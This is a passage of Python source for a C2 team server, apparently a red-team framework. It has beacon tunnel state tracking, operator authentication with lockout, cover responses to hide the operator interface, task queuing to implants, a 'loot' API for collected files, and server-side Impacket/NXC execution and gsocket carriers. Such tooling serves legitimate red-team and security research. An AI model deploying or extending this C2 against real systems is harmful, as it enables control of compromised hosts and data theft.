    them alone is a guess: the latest `tunnel` task was a `stop` and it has
    been answered, there is no relay row for the agent, and the agent is
    not reporting a running child. Until all three hold the stop stays
    owed, which is the safe direction.
    """
    last = _opshell_last_tunnel(agent_name)
    if last is None or (last.get("args") or "").strip() != "stop":
        return False
    if (last.get("status") or "") == "pending":
        return False
    if endpoint_row is not None:
        # The relay still shows the endpoint connected, so the channel is
        # up whatever the stop's answer said. The first version promised
        # this check in its docstring and did not make it, which let a
        # failed stop release the ownership that owed a retry.
        return False
    if _opshell_agent_reports_tunnel(agent_name):
        return False
    return True


def _opshell_agent_reports_tunnel(agent_name: str) -> bool:
    """Whether the agent itself last said its tunnel child was *running*.

    The beacon puts its tunnel's state in its check-in, so this is true of
    a channel whose relay is down -- which is exactly the case a `None`
    endpoint row cannot speak for. Without it a relay outage would leave a
    channel open for ever, because `may_stop` refuses a row it has not got.

    `running`, and nothing else. A child that has exited is still reported,
    deliberately: `{"pid", "running": False, "exit_code"}`
    (`beacon.py:7067`), because "a child that has died is reported rather
    than forgotten: that is the only signal an operator gets for a tunnel
    that crashed, and it is what confirms a stop they asked for". So a pid
    proves nothing. Reading one as "open" made every acknowledged stop
    leave a channel this view believed was still up, and the glyph then
    never queued another start.
    """
    info = agents.get(agent_name) or {}
    tunnel = info.get("tunnel")
    if not isinstance(tunnel, dict):
        return False
    return tunnel.get("running") is True


def _opshell_started_pid(entry) -> Optional[int]:
    """The pid a `tunnel start` reported, from its own output."""
    match = re.search(r"pid (\d+)", (entry or {}).get("output") or "")
    return int(match.group(1)) if match else None


def _opshell_tunnel_reported_gone(agent_name: str, expect_pid=None) -> bool:
    """Whether the agent's last check-in said *that* child has exited.

    The other half of `_opshell_agent_reports_tunnel`, and not its
    negation: "no report at all" means the beacon has never started a
    child and says nothing about one this view asked for, while
    `running: False` is the beacon confirming it is gone. The state uses
    this to stop saying `waiting` or `closing` for ever.

    `expect_pid` is what makes it safe to use after a start. The beacon
    builds its check-in -- `info["tunnel"]` included -- *before* it runs
    the tasks that check-in carries, so the report that arrives with a
    start's answer still describes the previous child. Taken at face value
    that read `idle` over a channel coming up, and said so for a whole
    interval. A report about a different pid is a report about a different
    child, and says nothing about this one.
    """
    info = agents.get(agent_name) or {}
    tunnel = info.get("tunnel")
    if not isinstance(tunnel, dict):
        return False
    if tunnel.get("running") is not False:
        return False
    if expect_pid is not None and tunnel.get("pid") != expect_pid:
        return False
    return True


def _opshell_report_is_stale_for(agent_name: str, entry) -> bool:
    """Whether the agent's tunnel report predates the answer to `entry`.

    The beacon builds its check-in -- `info["tunnel"]` included -- before
    it runs the tasks that check-in carries. So the report arriving with a
    task's answer describes the state *before* that task ran, in both
    directions: `running: False` beside a start's answer is the child that
    came before it, and `running: True` beside a stop's answer is the child
    the stop has just killed. Taken at face value the first said `idle`
    over a channel coming up and the second said `live` for a whole
    interval after a successful stop.
    """
    if entry is None or (entry.get("status") or "") == "pending":
        return False
    info = agents.get(agent_name) or {}
    tunnel = info.get("tunnel")
    if not isinstance(tunnel, dict):
        return False
    if ((entry.get("args") or "").strip() or "start") == "stop":
        return tunnel.get("running") is True
    expect = _opshell_started_pid(entry)
    return expect is not None and tunnel.get("pid") != expect


def _opshell_last_tunnel(agent_name: str):
    """That agent's most recent `tunnel` history entry, or None.

    `_tunnel_pending` answers "is one outstanding"; this answers "what was
    the last one, and how did it end". The state needs both: a start the
    beacon refused is neither pending nor open, and without this it looked
    exactly like a channel on its way down.
    """
    for entry in reversed(history.get(agent_name) or []):
        if entry.get("cmd") == "tunnel":
            return entry
    return None




def _auth_locked(address: str) -> bool:
    """Whether this address has guessed the operator token too often.

    Per address, not globally: a global counter would let anybody who can
    reach the operator socket lock the operator out of their own C2, which
    trades one denial for a worse one. The cost of per-address is that an
    attacker with many addresses gets the budget many times, and against a
    token of `secrets.token_urlsafe(24)` that is not the limit that matters.
    """
    now = time.time()
    stamps = [s for s in auth_failures.get(address, ())
              if now - s < AUTH_FAILURE_WINDOW]
    if stamps:
        auth_failures[address] = stamps
    else:
        auth_failures.pop(address, None)
    return len(stamps) >= AUTH_FAILURE_LIMIT


def _auth_failed(address: str) -> None:
    """Record a wrong token from this address."""
    auth_failures.setdefault(address, []).append(time.time())
    while len(auth_failures) > AUTH_FAILURE_ADDRESSES:
        auth_failures.pop(next(iter(auth_failures)))


def create_app(crypto: ServerCrypto, operator_token: str, data_dir: Path,
               server_config: Optional[dict] = None,
               operator_port: Optional[int] = None,
               listener_token: Optional[str] = None,
               supervisor=None, tunnel_supervisor=None,
               carrier_supervisor=None, manage_children=True) -> Flask:
    # The floors a previous process recorded. Here rather than in
    # `_load_state`, because `create_app` is what every entry point goes
    # through -- the CLI, the tests and the lab -- and a floor that only
    # the CLI reads would be a floor the lab could not prove.
    load_sequence_floors(data_dir)
    app = Flask(__name__)
    # Before anything reads a body. Werkzeug refuses past this with 413
    # without buffering the rest, which is the whole point: an
    # unauthenticated POST with a multi-gigabyte body used to be read into
    # memory and parsed as JSON before anything asked whether it was a
    # valid message.
    app.config["MAX_CONTENT_LENGTH"] = MAX_BODY_BYTES
    # The lockout record belongs to a running server, and building one
    # starts it empty. In production this happens once; in the suite it is
    # what keeps one test's deliberate wrong-token walk from locking
    # 127.0.0.1 out of every test that follows it in the same process --
    # which is exactly what happened the first time this landed, in 119
    # tests across one module.
    auth_failures.clear()
    static_dir = Path(__file__).parent / "static"
    _server_config = server_config or {}

    # ── Socket policy ──
    #
    # The operator interface and the beacon endpoint are served on separate
    # sockets, and a request is judged by the socket it arrived on. Not by
    # its path: beacon_handler is the catch-all POST /<path:path>, on
    # purpose, so a C2 profile can send beacons anywhere -- no prefix tells
    # the two audiences apart. werkzeug reports each listener's own port in
    # SERVER_PORT, so that is the discriminator.
    #
    # A request on the operator port may reach anything. A request on any
    # other socket may reach only beacon_handler, and is otherwise given the
    # catch-all's own cover answer, so a refusal is indistinguishable from
    # it -- a 403 or a 404 would tell a prober what is listening.
    #
    # operator_port=None means no split is configured and the policy allows
    # everything: one socket serves both, exactly as before. The test client
    # goes through no socket at all, so denying when the socket is unknown
    # would break every test and every single-socket deployment at once.
    if operator_port is not None:
        _operator_port = str(operator_port)

        @app.before_request
        def _socket_policy():
            if request.environ.get("SERVER_PORT") == _operator_port:
                return None
            if request.endpoint in _AGENT_SOCKET_ENDPOINTS:
                return None
            return _fake_response()

    # ── Operator auth ──

    def check_auth():
        auth = request.headers.get("Authorization", "")
        if not auth.startswith("Bearer "):
            return False
        # `hmac.compare_digest`, and over bytes rather than text: it raises
        # TypeError on two `str` arguments unless both are ASCII-only, and
        # neither side is ours to constrain -- the presented token arrives in
        # a request header and the real one is whatever the operator typed or
        # `secrets.token_urlsafe` produced. `==` could not raise; a 500 on
        # this path would be a new way to tell a good token from a bad one.
        return hmac.compare_digest(auth[7:].encode("utf-8"),
                                   str(operator_token).encode("utf-8"))

    def require_auth(f):
        from functools import wraps

        @wraps(f)
        def wrapper(*args, **kwargs):
            address = request.remote_addr or "-"
            if _auth_locked(address):
                # A lockout the right token walks through is not a lockout:
                # the attacker's next guess might be the right one. So the
                # address waits, whatever it presents.
                logger.warning("Operator auth locked out for %s",
                               repr(address[:64]))
                refusal = jsonify({"error": "too many attempts"})
                refusal.status_code = 429
                refusal.headers["Retry-After"] = str(
                    int(AUTH_FAILURE_WINDOW))
                return refusal
            if not check_auth():
                _auth_failed(address)
                return jsonify({"error": "unauthorized"}), 401
            # A correct token says this address is the operator's, so the
            # near-misses before it were typing and not guessing.
            auth_failures.pop(address, None)
            return f(*args, **kwargs)

        return wrapper

    # ── Static files ──

    @app.route("/static/<path:filename>")
    def serve_static(filename):
        return send_from_directory(str(static_dir), filename)

    @app.route("/logo.png")
    def serve_logo():
        logo = Path(__file__).parent.parent.parent / "static" / "trashpanda_logo.png"
        if logo.exists():
            return send_from_directory(str(logo.parent), logo.name)
        return "", 404

    @app.route("/logo.gif")
    def serve_logo_gif():
        logo = Path(__file__).parent.parent.parent / "static" / "logo.gif"
        if logo.exists():
            return send_from_directory(str(logo.parent), logo.name)
        return "", 404

    # ── Operator GUI ──

    @app.route("/")
    def index():
        # No authentication here, so nothing secret may be in the page: it
        # asks for the token and keeps it in sessionStorage.
        return _OPERATOR_HTML

    # ── Operator API ──

    @app.route("/api/agents", methods=["GET"])
    @require_auth
    def api_agents():
        agent_list = []
        now = time.time()
        for aid, info in agents.items():
            last = info.get("_last_seen_ts", 0)
            interval = info.get("interval", 300)
            if now - last < interval * 2:
                status = "online"
            elif now - last < interval * 5:
                status = "stale"
            else:
                status = "offline"
            agent_list.append({**info, "status": status,
                               "caps": info.get("caps") or []})
        return jsonify(agent_list)

    @app.route("/api/rescues/unattributed", methods=["GET"])
    @require_auth
    def api_rescues_unattributed():
        return jsonify({"unattributed": list(reversed(unattributed_rescues))})

    @app.route("/api/agents/<agent_id>", methods=["GET"])
    @require_auth
    def api_agent_detail(agent_id):
        if agent_id not in agents:
            return jsonify({"error": "not found"}), 404
        return jsonify({**agents[agent_id],
                        "caps": agents[agent_id].get("caps") or []})

    @app.route("/api/agents/<agent_id>/task", methods=["POST"])
    @require_auth
    def api_create_task(agent_id):
        if agent_id not in agents:
            return jsonify({"error": "not found"}), 404
        data = request.json
        if not isinstance(data, dict):
            # `request.json`, not `_json_object()`, and the guard here
            # rather than a swap of the reader: `request.json` raises on
            # JSON that does not parse, so a malformed body keeps the
            # framework's 400 instead of being read as `{}` and queueing a
            # task with an empty `cmd`. What it shares with the twelve
            # helper routes is the `.get` below, and that is what needed
            # guarding: with no `or {}` behind this reader, every
            # non-object reached it -- `[]`, `0`, `""`, `false` and `null`
            # as surely as `[1]` -- and answered 500.
            return jsonify({"error": "the request body must be a JSON "
                                     "object"}), 400
        lane = data.get("lane", "operator")
        if lane not in TASK_LANES:
            return jsonify({"error": f"lane must be one of {list(TASK_LANES)}"}), 400
        task = {
            "id": str(uuid.uuid4())[:8],
            "cmd": data.get("cmd", ""),
            "args": data.get("args", ""),
            "data": data.get("data", ""),
            "timeout": data.get("timeout", 300),
            "lane": lane,
            "queued": _now(),
            "status": "pending",
        }
        task_queues.setdefault(agent_id, []).append(task)
        history.setdefault(agent_id, []).append({
            "task_id": task["id"],
            "cmd": task["cmd"],
            "args": task["args"],
            "lane": lane,
            "timestamp": task["queued"],
            "status": "pending",
            "output": None,
        })
        _log_event("TASK", f"cmd={task['cmd']} args={task.get('args','')} "
                   f"lane={lane} task_id={task['id']}", agent_id=agent_id)
        return jsonify(task)

    @app.route("/api/agents/<agent_id>/history", methods=["GET"])
    @require_auth
    def api_history(agent_id):
        return jsonify(history.get(agent_id, []))

    @app.route("/api/agents/<agent_id>/scan", methods=["GET"])
    @require_auth
    def api_scan_get(agent_id):
        return jsonify(scan_store.get(agent_id, []))

    @app.route("/api/agents/<agent_id>/scan", methods=["POST"])
    @require_auth
    def api_scan_save(agent_id):
        data = request.get_json(silent=True)
        if not isinstance(data, list):
            return jsonify({"error": "expected array"}), 400
        scan_store[agent_id] = data
        _save_state(data_dir)
        return jsonify({"ok": True, "count": len(data)})

    @app.route("/api/tasks/<task_id>", methods=["GET"])
    @require_auth
    def api_task_result(task_id):
        if task_id in results:
            return jsonify(results[task_id])
        if task_id in dispatches:
            # Delivered. Over HTTPS, SMB or QUIC a result follows and
            # replaces this; over DNS it never will, because that channel is
            # tasking only -- and that difference is the whole reason this
            # status exists. The server cannot name the channel: all three
            # of the others arrive as an HTTP POST on the agent socket and
            # are indistinguishable, so "delivered" is reported for every
            # transport rather than for DNS alone.
            return jsonify({"task_id": task_id, "status": "dispatched",
                            "dispatched": dispatches[task_id]})
        # An unknown id and a queued one have always answered the same, and
        # this keeps that: a 404 here would be an oracle for which task ids
        # exist.
        return jsonify({"status": "pending"})

    # ── Logs API ──

    @app.route("/api/logs/server", methods=["GET"])
    @require_auth
    def api_logs_server():
        limit = request.args.get("limit", 200, type=int)
        cat = request.args.get("cat", "")
        entries = event_log
        if cat:
            entries = [e for e in entries if e["cat"] == cat.upper()]
        return jsonify(entries[-limit:])

    @app.route("/api/logs/agent/<agent_id>", methods=["GET"])
    @require_auth
    def api_logs_agent(agent_id):
        limit = request.args.get("limit", 200, type=int)
        entries = [e for e in event_log if e.get("agent") == agent_id]
        return jsonify(entries[-limit:])

    # ── Server config API ──

    @app.route("/api/server/config", methods=["GET"])
    @require_auth
    def api_server_config():
        now = time.time()
        online = sum(1 for a in agents.values()
                     if now - a.get("_last_seen_ts", 0) < a.get("interval", 300) * 2)
        key_b64 = base64.b64encode(crypto._key).decode()
        return jsonify({
            "host": _server_config.get("host", "0.0.0.0"),
            "port": _server_config.get("port", 8443),
            "operator_host": _server_config.get(
                "operator_host", _server_config.get("host", "0.0.0.0")),
            "operator_port": _server_config.get(
                "operator_port", _server_config.get("port", 8443)),
            "ssl": _server_config.get("ssl", False),
            "cert": _server_config.get("cert", ""),
            "key_type": _server_config.get("key_type", "explicit"),
            "enc_key": key_b64,
            "operator_token": operator_token,
            "data_dir": str(data_dir),
            "uptime": int(now - _server_config.get("start_time", now)),
            "agents_total": len(agents),
            "agents_online": online,
            "tasks_total": sum(len(h) for h in history.values()),
        })

    @app.route("/api/server/token", methods=["POST"])
    @require_auth
    def api_rotate_token():
        return jsonify({"error": "Token rotation requires server restart"}), 400

    # ── Loot API ──

    @app.route("/api/loot", methods=["GET"])
    @require_auth
    def api_loot_list():
        loot_dir = data_dir / "loot"
        items = []
        if loot_dir.exists():
            for agent_dir in sorted(loot_dir.iterdir()):
                if not agent_dir.is_dir():
                    continue
                aid = agent_dir.name
                for f in sorted(agent_dir.iterdir(), reverse=True):
                    if f.is_file():
                        items.append({
                            "agent_id": aid,
                            "filename": f.name,
                            "size": f.stat().st_size,
                            "mtime": time.strftime("%Y-%m-%d %H:%M:%S",
                                                   time.localtime(f.stat().st_mtime)),
                        })
        dl_dir = data_dir / "downloads"
        if dl_dir.exists():
            for agent_dir in sorted(dl_dir.iterdir()):
                if not agent_dir.is_dir():
                    continue
                aid = agent_dir.name
                for f in sorted(agent_dir.iterdir(), reverse=True):
                    if f.is_file():
                        items.append({
                            "agent_id": aid,
                            "filename": f.name,
                            "size": f.stat().st_size,
                            "mtime": time.strftime("%Y-%m-%d %H:%M:%S",
                                                   time.localtime(f.stat().st_mtime)),
                            "type": "download",
                        })
        return jsonify(items)

    @app.route("/api/loot/<agent_id>/<filename>", methods=["GET"])
    @require_auth
    def api_loot_download(agent_id, filename):
        # Both halves, because neither covers the other. `send_from_directory`
        # refuses a name that traverses -- this route used to join the two URL
        # segments by hand and give the result to `send_file`, which serves
        # whatever path it is handed, so `/api/loot/%2e%2e/key.pem` read out of
        # the data directory itself. And a name that traverses is not the only
        # way out: a symlink inside the agent's own directory has a name that
        # stays put and a target that does not, which `send_from_directory`'s
        # own string check cannot see. So the path is resolved first and
        # required to sit directly in an agent directory under the base --
        # which is the check that answers for the symlink. A directory and a
        # missing file both come back from `send_from_directory` as
        # `NotFound`, so they need no condition of their own here; the 404
        # below is this route's answer either way.
        for sub in ("loot", "downloads"):
            base = (data_dir / sub).resolve()
            try:
                resolved = (base / agent_id / filename).resolve(strict=True)
            except (OSError, RuntimeError, ValueError):
                continue
            if resolved.parent.parent != base:
                continue
            try:
                return send_from_directory(
                    str(base / agent_id), filename,
                    as_attachment=True, download_name=filename)
            except NotFound:
                continue
        return jsonify({"error": "not found"}), 404

    # ── Server-side tool execution (Impacket, NXC) ──

    # One entry per run, so the agent can have several tools running at once
    # without overwriting each other. The parameterless result endpoint keeps
    # the old single-slot contract for the GUI: it returns the newest run the
    # operator started.
    tool_runs: dict = {}
    tool_runs_lock = threading.Lock()

    def _start_run(tool, origin):
        # Created here, in the request handler, never in the worker thread:
        # the GUI polls the legacy endpoint and stops at the first status that
        # is not "running". If the entry only appeared once the thread got
        # going, an early poll would find the previous run, already "ok", and
        # render its output as this run's result.
        run = {"status": "running", "output": "", "tool": tool,
               "origin": origin, "started": time.time(), "truncated": False}
        run_id = uuid.uuid4().hex[:12]
        with tool_runs_lock:
            tool_runs[run_id] = run
            # Evict finished runs only, oldest first. Dropping by insertion
            # order alone would let 50 agent runs push out an operator tool
            # that is still executing: its own result endpoint would then
            # 404, and the legacy endpoint would report idle, so the GUI
            # panel would stop polling and render an error over a command
            # that is still going. The agent generates runs continuously, so
            # that is the likely case rather than the odd one. If every entry
            # is live the dict is allowed to exceed the cap — real
            # concurrency bounds it, and dropping a live run is worse.
            if len(tool_runs) > TOOL_RUNS_MAX:
                for old_id, old in list(tool_runs.items()):
                    if len(tool_runs) <= TOOL_RUNS_MAX:
                        break
                    if old is not run and old["status"] != "running":
                        del tool_runs[old_id]
        return run_id, run

    def _finish_run(run, output, status, tail=""):
        # status goes last: a poller that sees it leave "running" must find
        # the output already in place.
        room = TOOL_OUTPUT_MAX - len(tail)
        run["truncated"] = len(output) > room
        run["output"] = output[:room] + tail
        run["status"] = status

    def _run_view(run):
        return {k: run[k] for k in ("status", "output", "tool", "origin", "truncated")}

    def _run_server_cmd(run, command, timeout, use_shell):
        tool_name = run["tool"]
        try:
            r = subprocess.run(
                command, shell=use_shell, capture_output=True, text=True,
                timeout=timeout,
            )
            output = r.stdout
            if r.stderr:
                output += "\n--- STDERR ---\n" + r.stderr
            _finish_run(run, output, "ok" if r.returncode == 0 else "error")
            _log_event("TOOL", f"{tool_name} finished (exit={r.returncode})")
        except subprocess.TimeoutExpired as e:
            # TimeoutExpired carries what the child had written, as bytes even
            # with text=True, and None for a stream that stayed empty.
            output = _as_text(e.stdout)
            if e.stderr:
                output += "\n--- STDERR ---\n" + _as_text(e.stderr)
            _finish_run(run, output, "error",
                        tail=f"\n[timeout after {timeout}s, partial output]")
            _log_event("TOOL", f"{tool_name} timed out after {timeout}s")
        except Exception as e:
            _finish_run(run, f"[error: {e}]", "error")

    # ── Listeners and gsocket carriers (the 📡 panel) ──
    #
    # Two configuration blocks, one panel, and deliberately two
    # supervisors behind it. A listener is a process that terminates a
    # transport and POSTs ciphertext at its `relay_url`, and
    # `listeners/registry.py` validates it on `bind_host`, `bind_port`
    # and that URL. A carrier binds nothing and POSTs nothing: it is a
    # `gs-netcat` that listens on the Global Socket Relay Network under
    # one implant's secret and forwards what arrives into the beacon
    # socket this server already serves. Every one of those validations
    # would have to be special-cased away to make one fit there, and that
    # module exists to refuse configurations that cannot work -- so the
    # carrier has its own block and its own supervisor, the way the
    # tunnel server does, and this route merges their rows.

    # The empty state of a console that can act, and not the end of the
    # story it used to be. Until 2026-12-02 this sentence was the panel's
    # whole answer -- edit a file and restart -- which is exactly what
    # this console exists to replace; an operator opening it on a server
    # with nothing configured was being sent to do the old thing.
    #
    # The file is still named, because a deployment's own listeners
    # belong there and survive without the console's store. It is the
    # other half now rather than the only way.
    _NOTHING_CONFIGURED = (
        "No listeners yet, and no gsocket carriers either. Press "
        "New listener to make one here -- it is kept in this server's "
        "data directory and comes back serving after a restart. A "
        "listener the deployment owns goes in the c2.listeners block of "
        "raccoon.yaml instead; a c2.gsocket_carrier block configures a "
        "carrier. Everything in both ships disabled.")

    def _panel_supervisors():
        """Whichever of the two this deployment has, listeners first."""
        return [sup for sup in (supervisor, carrier_supervisor)
                if sup is not None]

    # How long a listing is reused. `Supervisor.status()` asks each
    # child's control socket with a five second timeout **while holding
    # the supervisor's lock**, so a console polling every two seconds, a
    # header polling beside it, and a second operator in another tab would
    # queue behind each other -- and against Start and Stop, which take
    # the same lock. One second is short enough that a state change shows
    # up on the next tick and long enough that the readers collapse into
    # one ask. The cache is here and not in the supervisor: the lock's
    # behaviour is a separate question from how often a panel asks.
    _LISTENER_CACHE_SECONDS = 1.0
    _listener_listing = {"at": 0.0, "rows": None}

    # What this app is managing, for `main()`'s teardown. The create route
    # can build a supervisor that `main` never saw, and a listener left
    # running holds its port against the next start while answering
    # beacons under the previous control token -- with the console
    # reporting `stopped`.
    app.raccoon_supervisor = supervisor
    # The same, for the tunnel. One object per deployment, and a create
    # route below that can build the supervisor `main()` was never
    # handed -- a tunnel child left behind holds the implant-facing port
    # and every build's PSK in memory.
    app.raccoon_tunnel_supervisor = tunnel_supervisor
    # Whether a create route may spawn a process at all. The supervisors
    # `main()` builds carry this already, from `--no-manage-listeners`;
    # the ones a create builds did not, so a server whose own help text
    # says it will "refuse to start or stop" them spawned one anyway --
    # and reported it as `not managed` after the next restart. Found by a
    # reviewer on 2026-12-02.
    manage_children = bool(manage_children)

    def _listener_rows():
        now = time.time()
        fresh = _listener_listing["rows"]
        if fresh is not None and now - _listener_listing["at"] < _LISTENER_CACHE_SECONDS:
            # A copy, because the caller enriches what it gets and the
            # next reader must not see the one before it twice over.
            return [dict(row) for row in fresh]
        rows = []
        for sup in _panel_supervisors():
            rows.extend(sup.status())
        _listener_listing["at"] = now
        _listener_listing["rows"] = rows
        return [dict(row) for row in rows]

    @app.route("/api/server/listeners", methods=["GET"])
    @require_auth
    def api_listeners():
        """What listeners and carriers exist, what state they are in, and why.

        One list, two row shapes. A listener's row reports the socket it
        binds; a carrier's reports `socket: null` and the implant
        identity it listens under, because it binds none.

        Operator socket only. The agent socket serves the beacon endpoint
        and the DNS tasking route and nothing else, so a beacon that asked
        for this gets the cover answer -- which matters more here than for
        most routes, because this one can start and stop processes.
        """
        present = _panel_supervisors()
        if not present:
            return jsonify({
                "listeners": [_beacon_socket_row()],
                "managed": False,
                "detail": _NOTHING_CONFIGURED,
            })
        rows = [_beacon_socket_row()] + _enriched(_listener_rows())
        # Both supervisors are built from the same --no-manage-listeners
        # flag, so they agree in every shipped deployment; `all` is here
        # so that a future one in which they disagree errs toward saying
        # the controls cannot be trusted rather than toward enabling
        # buttons that would refuse. Each row carries its own
        # `can_control` regardless, which is what the panel disables on.
        managed = all(sup.managed for sup in present)
        return jsonify({
            "listeners": rows,
            "managed": managed,
            "detail": "" if managed else (
                "this deployment does not manage listener or carrier "
                "processes"),
        })

    def _beacon_socket_row():
        """The team server's own beacon socket, as a row.

        Marked `builtin` and `can_control: false`, because it is neither a
        process this server spawned nor one it can stop: the socket is
        bound by `main()` from `--port` and rebinding it at runtime is not
        something this round does. A row that looked controllable and was
        not would be the worse lie.
        """
        port = _server_config.get("port", 8443)
        return {
            "name": BEACON_SOCKET_ROW,
            "transport": "https",
            "enabled": True,
            "bind_host": _server_config.get("host", "0.0.0.0"),
            "bind_port": port,
            "state": "running",
            "pid": os.getpid(),
            "detail": "this team server's own beacon socket, from --port",
            "counters": {},
            "can_control": False,
            "builtin": True,
            "origin": "launch flag",
            "relay_url": "",
            "uptime": None,
            "identity": "",
            # The same two words a real https listener's row shows, so
            # one state does not have two names in one table.
            "settings": {"tls": "tls" if _server_config.get("ssl")
                         else "plain",
                         "cert_file": _server_config.get("cert", "")},
        }

    def _enriched(rows):
        """A supervisor's rows, plus what the console and the payload form need.

        `settings` and `relay_url` are the gap this round started from: the
        Beacon Generator asks an operator to type a DNS zone and an SMB
        pipe name, and those values were in no answer this server gave, so
        the only way to read them was to open the YAML.
        """
        for row in rows:
            row.setdefault("builtin", False)
            # `settings` and `relay_url` come from the row itself now.
            # They used to be read out of `sup.specs` here, which is the
            # coupling the interface fence exists to forbid -- a stand-in
            # that forwards the four methods has no `specs`, and that is
            # how this panel's one control answered 500 under the
            # environment the figures are shot from, on 2026-12-01.
            row.setdefault("settings", {})
            row.setdefault("relay_url", "")
            row.setdefault("uptime", None)
            # A carrier's row reports an implant identity where a
            # listener's reports a host and port. Defaulted here so the
            # table has one row shape to draw and does not have to know
            # which supervisor produced a row.
            row.setdefault("identity", "")
            row["origin"] = listener_origin.get(row.get("name"), "yaml")
            failure = listener_boot_failures.get(row.get("name"))
            if failure and row.get("state") != "running":
                # A start that never produced a child leaves the
                # supervisor saying "configured, not started", which is
                # true and says nothing about why.
                row["detail"] = ("%s -- %s" % (row.get("detail"), failure)
                                 if row.get("detail") else failure)
        return rows

    def _listener_relay_url(transport):
        """Where a listener created here should carry what it receives.

        Computed rather than asked: it is this server's own beacon socket,
        and an operator typing it is an operator who can get it wrong in a
        way whose only symptom is a beacon that never checks in. DNS takes
        the socket root and appends its own path; the others take the full
        beacon endpoint -- the asymmetry `docs/LISTENERS.md` records.
        """
        host = _server_config.get("host", "127.0.0.1")
        if host in ("0.0.0.0", "", "*", "::"):
            host = "127.0.0.1"
        root = "%s://%s:%d" % ("https" if _server_config.get("ssl")
                               else "http", host,
                               _server_config.get("port", 8443))
        return root if transport == "dns" else root + "/api/v1/beacon"

    def _store_entries():
        return load_stored_listeners(data_dir)

    def _remember_whether_it_should_come_back(name, serving):
        """Record in the store that this listener was (not) serving.

        The boot pass starts what the store says was serving, so the
        store has to be told. It was written only by a create that
        carried `start: true`, which left two holes: a listener started
        from the console's own Start button did not come back after a
        restart, and one an operator stopped came back anyway -- a port
        they had deliberately closed, re-opened. Found by a reviewer on
        2026-12-02.

        Only the console's own listeners: a configured one must not
        quietly gain a copy in the store, or taking it out of
        `configs/raccoon.yaml` would stop working.
        """
        entries = _store_entries()
        changed = False
        for entry in entries:
            if entry.get("name") == name and bool(entry.get("enabled")) != serving:
                entry["enabled"] = serving
                changed = True
        if not changed:
            return
        try:
            save_stored_listeners(data_dir, entries)
        except OSError as exc:
            # The listener did start or stop; only the memory of it
            # failed. Said once, where an operator can see it, rather
            # than turning a working control into a 500.
            logger.warning("listener %r changed state but %s could not be "
                           "written (%s), so a restart will not know",
                           name, LISTENER_STORE_FILE, exc)

    def _yaml_listeners():
        """The config block this server started with, in config shape."""
        return {"c2": {"listeners": list(yaml_listener_entries)}}

    @app.route("/api/server/listeners", methods=["POST"])
    @require_auth
    def api_listener_create():
        """Take charge of a listener the operator just described.

        Validated by `load_listeners` over the YAML's entries, every
        entry already stored, and this one -- the same call the next start
        runs. That is the whole promise: what this accepts, the next start
        accepts, and the refusal an operator reads is the registry's own
        sentence rather than a second opinion written here.
        """
        nonlocal supervisor

        body = request.get_json(silent=True)
        if not isinstance(body, dict):
            return jsonify({"error": "this route takes a JSON object "
                                     "describing one listener"}), 400

        name = str(body.get("name") or "").strip()
        transport = str(body.get("transport") or "").strip()
        if not name:
            return jsonify({"error": "a listener needs a name: it is what "
                                     "start and stop act on and what the "
                                     "console shows"}), 400
        if name == BEACON_SOCKET_ROW:
            return jsonify({
                "error": "%r is the name of the row that stands for this "
                         "server's own beacon socket, so a listener cannot "
                         "have it: the table would show two rows meaning "
                         "different things" % BEACON_SOCKET_ROW}), 400
        if not transport:
            return jsonify({"error": "a listener needs a transport"}), 400
        try:
            port = int(body.get("bind_port"))
        except (TypeError, ValueError):
            return jsonify({"error": "bind_port must be a whole number; a "
                                     "listener is reached at a fixed port "
                                     "because the beacon is built with "
                                     "one"}), 400

        settings = body.get("settings")
        entry = {
            "name": name,
            "transport": transport,
            "enabled": False,
            "bind_host": str(body.get("bind_host") or "0.0.0.0"),
            "bind_port": port,
            "relay_url": (str(body.get("relay_url") or "").strip()
                          or _listener_relay_url(transport)),
        }
        if isinstance(settings, dict) and settings:
            entry["settings"] = {str(key): str(value)
                                 for key, value in settings.items()}

        stored = _store_entries()
        # Two steps, because the two halves are forgiven differently.
        # First `specs_from`, which settles what this server actually has
        # and drops a stored entry an older version wrote. Then the new
        # entry against exactly that, strictly: `specs_from` would warn
        # and drop this one too, and an operator who just pressed Create
        # is owed the registry's sentence rather than a silent nothing.
        specs_from(_yaml_listeners(), stored)
        from software.c2.listeners.registry import load_listeners

        try:
            specs = load_listeners(
                {"c2": {"listeners": list(accepted_listener_entries)
                        + [entry]}})
        except ValueError as exc:
            return jsonify({"error": str(exc)}), 400
        made = {spec.name: spec for spec in specs}.get(name)
        if made is None:                      # pragma: no cover - defensive
            return jsonify({"error": "that listener was accepted and then "
                                     "could not be found, which is a bug "
                                     "in this route"}), 500
        refusal = refuse_dns_without_token(specs, listener_token)
        if refusal:
            return jsonify({"error": refusal}), 400

        if supervisor is None:
            # No `--config` and nothing stored yet, so there was no
            # supervisor to add to. Built here rather than at startup,
            # which keeps the lazy imports honest: the transport modules
            # are loaded by a deployment that asked to manage listeners,
            # and an operator pressing New is that deployment asking.
            from software.c2.listeners.supervisor import Supervisor

            supervisor = Supervisor([], listener_token=listener_token,
                                    server_header=server_banner(),
                                    managed=manage_children)
            # Published on the app, because `main()`'s teardown has to
            # stop the supervisor this server is *using* and not the one
            # it was handed at startup -- which here was None.
            app.raccoon_supervisor = supervisor
        try:
            row = supervisor.add(made)
        except (SupervisorError, CarrierError) as exc:
            return jsonify({"error": str(exc)}), 409

        start_refused = None
        if body.get("start"):
            try:
                row = supervisor.start(name)
            except (SupervisorError, CarrierError) as exc:
                # Created, not started, and both facts go back. A listener
                # on a privileged port may need its socket unit first, and
                # failing to start is not failing to create.
                start_refused = "listener %r was created but did not start: %s" % (name, exc)
                logger.info("%s", start_refused)
            else:
                entry["enabled"] = True

        save_stored_listeners(data_dir, stored + [entry])
        specs_from(_yaml_listeners(), _store_entries())
        row = _enriched([row])[0]
        answer = {"listener": row}
        if start_refused:
            answer["start_refused"] = start_refused
        return jsonify(answer), 201

    @app.route("/api/server/listeners/<name>", methods=["DELETE"])
    @require_auth
    def api_listener_remove(name):
        """Stop being responsible for a listener the console created.

        Only one the console created: a listener in `configs/raccoon.yaml`
        would come straight back on the next start, and a control that
        appeared to remove it would have lied about what it did.
        """
        nonlocal supervisor

        stored = _store_entries()
        if not any(entry.get("name") == name for entry in stored):
            if name == BEACON_SOCKET_ROW:
                return jsonify({
                    "error": "that row is this server's own beacon socket, "
                             "not a listener: its port comes from --port "
                             "and it stops when the server does"}), 409
            known = {row.get("name")
                     for sup in _panel_supervisors() for row in sup.status()}
            if name in known:
                return jsonify({
